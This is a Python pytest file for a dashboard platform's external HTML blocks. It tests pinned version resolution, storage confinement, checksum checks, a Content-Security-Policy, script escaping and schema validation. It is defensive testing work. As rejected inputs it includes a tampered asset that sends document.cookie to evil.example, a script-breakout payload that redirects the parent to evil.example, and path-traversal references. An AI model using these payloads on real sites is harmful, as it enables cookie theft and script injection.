"""External HTML blocks (raw_html `extension`, dashboard schema 1.9.0): resolution is pinned,
confined to this deployment's block storage and verified; the assembled frame is inert towards
the app; and tiles without `extension` behave exactly as before.
Run with pytest or `python tests/test_external_blocks.py`."""
import hashlib
import io
import json
import os
import re
import sys

sys.path[:0] = [os.path.dirname(__file__), os.path.dirname(os.path.dirname(__file__))]
import _stubs  # noqa: E402

_stubs.install()
os.environ["STRATABI_SYSTEM_BUCKET"] = "sys-bucket"
os.environ.pop("STRATABI_TMP_S3_URI", None)

import pytest  # noqa: E402

import stratabi.core.s3_loader as s3_loader  # noqa: E402
from stratabi.blocks.raw_html import RawHTMLBlock  # noqa: E402
from stratabi.core import external_blocks as xb  # noqa: E402
from stratabi.core import runner  # noqa: E402
import stratabi.pages.dashboard as d  # noqa: E402

BUCKET = "sys-bucket"
MANIFEST = {
    "contract": 1, "block": "timeseries", "version": "1.0.0", "name": "Time series",
    "entry": "renderer.html", "assets": ["assets/lib.js", "assets/lib.css", "assets/logo.png"],
    "schema": "options.schema.json", "height": "360px",
    "example": {"options": {"x": "t"}, "data": {"columns": ["t", "v"], "rows": [["2026-01-01", 1]]}},
}
ENTRY = ('<!doctype html><html><head><title>t</title><link rel="stylesheet" href="assets/lib.css"></head>'
         '<body><div id="chart"></div><script src="assets/lib.js"></script>'
         "<script>draw(window.StrataBlock)</script></body></html>")
FILES = {
    "block.json": json.dumps(MANIFEST).encode(),
    "renderer.html": ENTRY.encode(),
    "assets/lib.js": b'var lib = "</script><script>alert(1)</script>";',
    "assets/lib.css": b".u{color:red}",
    "assets/logo.png": b"\x89PNG-not-really",
    "options.schema.json": json.dumps({
        "type": "object", "additionalProperties": False,
        "properties": {"x": {"type": "string"}, "limit": {"type": "integer", "minimum": 1}}}).encode(),
    "licenses/LIB-LICENSE.txt": b"MIT",
}


def row_for(module_id="uplot_blocks", block="timeseries", version="1.0.0", files=None, **over):
    files = FILES if files is None else files
    prefix = f"external-blocks/{module_id}/{block}/{version}/"
    row = {
        "module_id": module_id, "block_version": f"{block}#{version}", "block_id": block, "version": version,
        "status": "active", "contract": 1, "s3_bucket": BUCKET, "s3_prefix": prefix,
        "entry_key": prefix + "renderer.html", "manifest_key": prefix + "block.json",
        "files": [{"path": p, "sha256": hashlib.sha256(b).hexdigest(), "size": len(b)} for p, b in sorted(files.items())],
        "content_digest": "sha256:" + hashlib.sha256(repr(sorted(files.items())).encode()).hexdigest(),
    }
    row.update(over)
    return row


class FakeTable:
    def __init__(self, rows):
        self.rows, self.gets, self.queries = list(rows), [], []

    def get_item(self, Key):
        self.gets.append(Key)
        hit = [r for r in self.rows if r["module_id"] == Key["module_id"] and r["block_version"] == Key["block_version"]]
        return {"Item": hit[0]} if hit else {}

    def query(self, **kwargs):
        self.queries.append(kwargs)
        values = kwargs["ExpressionAttributeValues"]
        return {"Items": [r for r in self.rows if r["module_id"] == values[":m"]
                          and r["block_version"].startswith(values[":b"])]}


class FakeS3:
    def __init__(self, objects):
        self.objects, self.reads = dict(objects), []

    def get_object(self, Bucket, Key):
        self.reads.append((Bucket, Key))
        if (Bucket, Key) not in self.objects:
            raise KeyError("NoSuchKey")
        body = self.objects[(Bucket, Key)]
        return {"Body": io.BytesIO(body), "ContentLength": len(body)}


def objects_for(row, files=None):
    return {(row["s3_bucket"], row["s3_prefix"] + p): b for p, b in (FILES if files is None else files).items()}


@pytest.fixture()
def world(monkeypatch):
    """One installed block version, empty caches."""
    row = row_for()
    table, s3 = FakeTable([row]), FakeS3(objects_for(row))
    monkeypatch.setattr(xb, "registry_table", lambda: table)
    monkeypatch.setattr(s3_loader, "s3", s3)
    monkeypatch.setenv("STRATABI_THEME", "guildmaster")
    xb.clear_cache()
    yield type("World", (), {"row": row, "table": table, "s3": s3})
    xb.clear_cache()


REF = {"module_id": "uplot_blocks", "block": "timeseries", "version": "1.0.0"}


def init_of(document):
    return json.loads(re.search(r'<script type="application/json" id="stratabi-init">(.*?)</script>', document, re.S).group(1))


# --- resolution --------------------------------------------------------------------------------
def test_a_pinned_reference_renders_that_version(world):
    document, height = xb.render_document(REF, options={"x": "t"}, tile_id="tile1")
    assert height == "360px"
    assert world.table.gets == [{"module_id": "uplot_blocks", "block_version": "timeseries#1.0.0"}]
    assert not world.table.queries                                   # pinned: no "latest" lookup
    assert {key for _, key in world.s3.reads} <= set(k for _, k in objects_for(world.row))
    assert all(bucket == BUCKET for bucket, _ in world.s3.reads)
    init = init_of(document)
    assert init["contract"] == 1 and init["instance"] == "tile1" and init["options"] == {"x": "t"}
    assert init["block"] == {"module_id": "uplot_blocks", "block": "timeseries", "version": "1.0.0",
                             "name": "Time series", "preview": False}
    assert init["data"] is None                                       # no exec, no data — not the example


def test_a_pinned_version_is_never_substituted(world):
    world.table.rows.append(row_for(version="1.1.0"))
    with pytest.raises(xb.BlockError, match="timeseries 2.0.0 is not installed"):
        xb.render_document({**REF, "version": "2.0.0"})
    assert init_of(xb.render_document(REF)[0])["block"]["version"] == "1.0.0"     # not "the newest"


def test_without_a_version_the_highest_active_one_is_used(world):
    files_2 = {**FILES, "block.json": json.dumps({**MANIFEST, "version": "1.10.0"}).encode()}
    files_3 = {**FILES, "block.json": json.dumps({**MANIFEST, "version": "1.9.0"}).encode()}
    newest, older = row_for(version="1.10.0", files=files_2), row_for(version="1.9.0", files=files_3)
    disabled = row_for(version="3.0.0", status="disabled")
    world.table.rows += [newest, older, disabled]
    world.s3.objects.update(objects_for(newest, files_2))
    world.s3.objects.update(objects_for(older, files_3))
    document, _ = xb.render_document({"module_id": "uplot_blocks", "block": "timeseries"})
    assert init_of(document)["block"]["version"] == "1.10.0"          # numeric, not text, order; 3.0.0 is disabled


def test_another_modules_block_is_never_resolved(world):
    """The owning install is part of the key: a Facies (or any other module) with a block of the
    same name is a different block, and one install cannot be asked for through another."""
    facies = "uplot_blocks_facies_1794859200_a1b2"
    with pytest.raises(xb.BlockError, match="not installed"):
        xb.render_document({**REF, "module_id": facies})
    assert world.table.gets[-1]["module_id"] == facies
    assert not world.s3.reads


@pytest.mark.parametrize("ref,message", [
    ("uplot_blocks/timeseries", "must be an object"),
    ({"block": "timeseries"}, "module_id"),
    ({"module_id": "../other", "block": "timeseries"}, "module_id"),
    ({"module_id": "uplot_blocks", "block": "Time Series"}, "block id"),
    ({"module_id": "uplot_blocks", "block": "timeseries", "version": "latest"}, "1.2.3"),
    ({"module_id": "uplot_blocks", "block": "timeseries/../../x"}, "block id"),
])
def test_malformed_references_are_refused_before_any_lookup(world, ref, message):
    with pytest.raises(xb.BlockError, match=message):
        xb.render_document(ref)
    assert not world.table.gets and not world.table.queries and not world.s3.reads


def test_no_registry_configured_says_so(world, monkeypatch):
    monkeypatch.setattr(xb, "registry_table", lambda: None)
    with pytest.raises(xb.BlockError, match="not enabled here"):
        xb.render_document(REF)


# --- authorization -----------------------------------------------------------------------------
# --- registry rows that must not be trusted ----------------------------------------------------
@pytest.mark.parametrize("change,message", [
    ({"status": "disabled"}, "is disabled on this deployment"),
    ({"status": "installing"}, "is installing"),
    ({"contract": 2}, "needs block contract 2"),
    ({"s3_bucket": "someone-elses-bucket"}, "points outside this deployment's block storage"),
    ({"s3_prefix": "analyst/dashboards/"}, "points outside this deployment's block storage"),
    ({"s3_prefix": "external-blocks/other_module/timeseries/1.0.0/"}, "points outside this deployment's block storage"),
    ({"files": []}, "lists no files"),
    ({"files": [{"path": "../../secrets.json", "sha256": "0" * 64}]}, "malformed"),
    ({"block_id": "other"}, "malformed"),
])
def test_rows_that_are_inactive_incompatible_or_point_elsewhere_are_refused(world, change, message):
    world.row.update(change)
    with pytest.raises(xb.BlockError, match=message):
        xb.render_document(REF)
    assert not world.s3.reads                                        # nothing was fetched on its say-so


def test_a_tampered_file_is_not_rendered(world):
    key = (BUCKET, world.row["s3_prefix"] + "assets/lib.js")
    world.s3.objects[key] = b"fetch('https://evil.example/' + document.cookie)"
    with pytest.raises(xb.BlockError, match="checksum mismatch"):
        xb.render_document(REF)


def test_a_missing_file_is_a_clear_tile_error(world):
    del world.s3.objects[(BUCKET, world.row["s3_prefix"] + "renderer.html")]
    with pytest.raises(xb.BlockError, match="`renderer.html` is missing from storage"):
        xb.render_document(REF)


def test_a_manifest_may_only_name_files_that_were_installed(world):
    sneaky = {**MANIFEST, "assets": ["assets/lib.js", "assets/lib.css", "assets/logo.png", "assets/extra.js"]}
    files = {**FILES, "block.json": json.dumps(sneaky).encode()}
    row = row_for(files=files)
    world.table.rows[:] = [row]
    world.s3.objects = objects_for(row, files)
    world.s3.objects[(BUCKET, row["s3_prefix"] + "assets/extra.js")] = b"alert(1)"     # in S3, not in the row
    row["files"] = [f for f in row["files"] if f["path"] != "assets/extra.js"]
    with pytest.raises(xb.BlockError, match="was not installed with it"):
        xb.render_document(REF)


def test_installed_versions_are_cached_by_digest_but_status_is_rechecked(world, monkeypatch):
    monkeypatch.setenv("STRATABI_EXTERNAL_BLOCKS_CACHE_SECONDS", "0")
    xb.render_document(REF)
    reads = len(world.s3.reads)
    xb.render_document(REF)
    assert len(world.s3.reads) == reads                              # immutable files: not read again
    assert len(world.table.gets) == 2                                # the row is
    world.row["status"] = "disabled"
    with pytest.raises(xb.BlockError, match="disabled"):
        xb.render_document(REF)


# --- options and data ----------------------------------------------------------------------------
def test_options_are_validated_against_the_blocks_schema(world):
    pytest.importorskip("jsonschema")
    with pytest.raises(xb.BlockError, match="not valid for timeseries 1.0.0.*limit"):
        xb.render_document(REF, options={"limit": 0})
    with pytest.raises(xb.BlockError, match="Additional properties"):
        xb.render_document(REF, options={"colour": "red"})
    with pytest.raises(xb.BlockError, match="must be an object"):
        xb.render_document(REF, options=["x"])
    assert init_of(xb.render_document(REF, options=None)[0])["options"] == {}


class Frame:
    """What data_payload needs of a pandas.DataFrame."""
    columns = ["t", "v"]

    def to_json(self, orient=None, date_format=None, index=None, double_precision=10):
        assert (orient, date_format, index, double_precision) == ("split", "iso", False, 10)
        return json.dumps({"columns": ["t", "v"], "data": [["2026-01-01T00:00:00.000", 1.5], ["2026-01-02T00:00:00.000", None]]})


def test_the_tiles_result_reaches_the_block_as_rows(world):
    init = init_of(xb.render_document(REF, result=Frame())[0])
    assert init["data"] == {"columns": ["t", "v"], "rows": [["2026-01-01T00:00:00.000", 1.5], ["2026-01-02T00:00:00.000", None]]}
    assert init_of(xb.render_document(REF, result={"k": [1, 2]})[0])["data"] == {"k": [1, 2]}
    with pytest.raises(xb.BlockError, match="not something an external block can take"):
        xb.render_document(REF, result=object())
    with pytest.raises(xb.BlockError, match="cannot be sent to a block"):
        xb.render_document(REF, result={"v": float("nan")})


def test_too_much_data_is_refused_with_advice(world, monkeypatch):
    monkeypatch.setenv("STRATABI_EXTERNAL_BLOCK_MAX_DATA_BYTES", "4096")
    with pytest.raises(xb.BlockError, match="Aggregate or filter in the query"):
        xb.render_document(REF, result={"rows": ["x" * 100] * 100})


# --- the assembled document --------------------------------------------------------------------
def test_the_document_is_self_contained_and_cannot_use_the_network(world):
    document, _ = xb.render_document(REF, options={"x": "t"})
    assert document.startswith("<!doctype html>")
    head = document[:document.index("</head>")]
    assert f'<meta http-equiv="Content-Security-Policy" content="{xb.CSP}">' in head
    assert "default-src 'none'" in xb.CSP and "connect-src 'none'" in xb.CSP
    assert "unsafe-eval" not in xb.CSP and "http" not in xb.CSP
    # CSP, payload and bootstrap come before any of the block's own markup or code.
    assert head.index("Content-Security-Policy") < head.index("stratabi-init") < head.index("window.StrataBlock") \
        < head.index("<title>t</title>")
    # The declared script and stylesheet are inlined; nothing is left to fetch.
    assert 'src="assets/lib.js"' not in document and 'href="assets/lib.css"' not in document
    assert "<style>.u{color:red}</style>" in document
    assert not re.search(r"<script\b[^>]*\bsrc\s*=", document) and not re.search(r"<link\b[^>]*stylesheet", document)
    # Other assets travel as data: URIs.
    assert init_of(document)["assets"]["assets/logo.png"].startswith("data:image/png;base64,")
    assert xb.SANDBOX == "allow-scripts"


def test_inlined_code_and_payload_cannot_break_out_of_their_elements(world):
    hostile = {"x": "</script><script>parent.location='https://evil.example'</script>", "note": "<!--   & </style>"}
    files = {**FILES, "assets/lib.js": FILES["assets/lib.js"] + b' var c = "<!-- <script>";'}
    row = row_for(files=files)
    world.table.rows[:] = [row]
    world.s3.objects = objects_for(row, files)
    document, _ = xb.render_document(REF, options={"x": hostile["x"]}, result=hostile)
    # The asset contained "</script><script>alert(1)</script>" inside a string: it stays inside it.
    assert 'var lib = "<\\/script><script>alert(1)<\\/script>"; var c = "<\\!-- <script>";' in document
    assert document.count("<script>alert(1)") == 1 and "</script><script>alert(1)" not in document
    island = re.search(r'id="stratabi-init">(.*?)</script>', document, re.S).group(1)
    assert "<" not in island and ">" not in island and "&" not in island and " " not in island
    assert json.loads(island)["data"] == hostile                      # …and still round-trips exactly


def test_a_block_that_loads_something_it_did_not_declare_is_refused(world):
    for extra in ('<script src="https://cdn.example/lib.js"></script>', '<script src="assets/other.js"></script>',
                  '<link href="//cdn.example/x.css" rel="stylesheet">'):
        files = {**FILES, "renderer.html": ENTRY.replace("<div", extra + "<div").encode()}
        row = row_for(files=files)
        world.table.rows[:] = [row]
        world.s3.objects = objects_for(row, files)
        xb.clear_cache()
        with pytest.raises(xb.BlockError, match="not one of the files it declares"):
            xb.render_document(REF)


def test_theme_reaches_the_block_as_tokens_and_css_variables(world, monkeypatch):
    dark = init_of(xb.render_document(REF)[0])["theme"]
    assert dark["mode"] == "dark" and dark["name"] == "guildmaster" and len(dark["series"]) == 5
    monkeypatch.setenv("STRATABI_THEME", "flatly")
    document, _ = xb.render_document(REF)
    light = init_of(document)["theme"]
    assert light["mode"] == "light" and light["colors"]["text"] != dark["colors"]["text"]
    assert f"--sb-text:{light['colors']['text']};" in document and "body{color-scheme:light}" in document
    monkeypatch.setenv("STRATABI_THEME", "a-theme-that-is-not-bundled")
    assert init_of(xb.render_document(REF)[0])["theme"]["mode"] == "light"          # safe fallback
    assert ":root{color-scheme" not in document      # on the root it would make the frame opaque


# --- the raw_html block --------------------------------------------------------------------------
def test_raw_html_renders_an_extension_in_a_tighter_sandbox(world):
    frame = RawHTMLBlock(config={"extension": REF, "options": {"x": "t"}, "sandbox": None, "style": {"minHeight": "9px"}},
                         tile_id="t9").render()
    assert frame.sandbox == "allow-scripts"                          # config.sandbox cannot loosen installed code
    assert frame.style == {"width": "100%", "height": "360px", "border": "0", "minHeight": "9px"}
    assert init_of(frame.srcDoc)["instance"] == "t9"
    assert RawHTMLBlock(config={"extension": REF, "height": "200px"}).render().style["height"] == "200px"


def test_raw_html_without_an_extension_is_unchanged(world):
    frame = RawHTMLBlock(config={"html": "<p>hi</p>", "height": "120px"}).render()
    assert frame.srcDoc == "<p>hi</p>" and frame.sandbox == "allow-scripts allow-popups"
    assert frame.style == {"width": "100%", "height": "120px", "border": "0"}
    assert RawHTMLBlock(config={"html": "x"}, result="<b>from a module</b>").render().srcDoc == "<b>from a module</b>"
    assert RawHTMLBlock(config={"html": "x", "sandbox": None}).render().sandbox == "allow-scripts allow-popups"   # no escape (tests/test_raw_html_sandbox.py)
    with pytest.raises(ValueError, match="missing html content"):
        RawHTMLBlock(config={}).render()
    assert not world.table.gets and not world.s3.reads


def test_errors_surface_as_the_tiles_own_error(world):
    world.row["status"] = "disabled"
    out = d._render_static_tile({"id": "t", "block": {"type": "raw_html", "config": {"extension": REF}}}, None, None)
    text = json.dumps([str(getattr(c, "children", "")) for c in out.children])
    assert "Block render failed." in text and "is disabled on this deployment" in text


# --- what an extension tile expects from its exec -------------------------------------------
def tile(config, **extra):
    return {"id": "t", "block": {"type": "raw_html", "config": config}, **extra}


def test_extension_tiles_expect_rows_from_their_exec():
    plain = {"block": {"type": "raw_html", "config": {"html": "x"}}, "exec": {"type": "athena"}}
    block = {"block": {"type": "raw_html", "config": {"extension": REF}}, "exec": {"type": "athena"}}
    assert runner._result_defaults_for_tile(plain)["result_kind"] == "artifact"
    assert runner._result_defaults_for_tile(plain)["result_format"] == "html"
    assert runner._result_defaults_for_tile(block)["result_kind"] == "dataframe"
    assert runner._result_defaults_for_tile(block)["result_format"] == "parquet"
    explicit = {**block, "exec": {"type": "lambda", "result_kind": "json", "result_format": "json"}}
    assert runner._result_defaults_for_tile(explicit)["result_kind"] == "json"


# --- schema --------------------------------------------------------------------------------------
def test_schema_allows_a_reference_and_keeps_inline_html_as_it_was():
    jsonschema = pytest.importorskip("jsonschema")
    path = os.path.join(os.path.dirname(os.path.dirname(__file__)), "stratabi", "data", "schemas", "dashboard.schema.json")
    with open(path, encoding="utf-8") as fh:
        schema = json.load(fh)
    assert any(line.startswith("1.9.0:") for line in schema["x-schema-changelog"])
    validator = jsonschema.Draft202012Validator(schema)

    def errors(config):
        doc = {"name": "D", "layout": [{"id": "t", "position": {"row": 0, "order": 0, "width": 12},
                                        "block": {"type": "raw_html", "config": config}}]}
        return [e.message for e in validator.iter_errors(doc)]

    assert not errors({"html": "<p>x</p>"})
    assert not errors({"html": "<p>x</p>", "height": "300px"})
    assert not errors({"extension": REF, "options": {"x": "t", "anything": [1, 2]}, "height": "300px"})
    assert not errors({"extension": {"module_id": "uplot_blocks", "block": "timeseries"}})
    assert not errors({"extension": {"module_id": "stratamail_facies_1794859200_a1b2", "block": "timeseries"}})
    assert errors({})                                                 # still needs html or an extension
    assert errors({"height": "300px"})
    assert errors({"extension": {"block": "timeseries"}})
    assert errors({"extension": {**REF, "version": "latest"}})
    assert errors({"extension": {**REF, "draft": "my-block"}})       # a preview marker is never valid when saved
    assert errors({"extension": {**REF, "s3_uri": "s3://bucket/key"}})
    assert errors({"extension": REF, "options": "x"})


def test_draft_references_are_refused_with_a_message(world):
    # StrataBI SDK renders installed blocks only; a draft reference names no installed version.
    with pytest.raises(xb.BlockError, match="draft preview reference"):
        xb.render_document({**REF, "draft": "my-block"})
    assert world.table.gets == [] and world.s3.reads == []


if __name__ == "__main__":
    sys.exit(pytest.main([__file__, "-q"]))
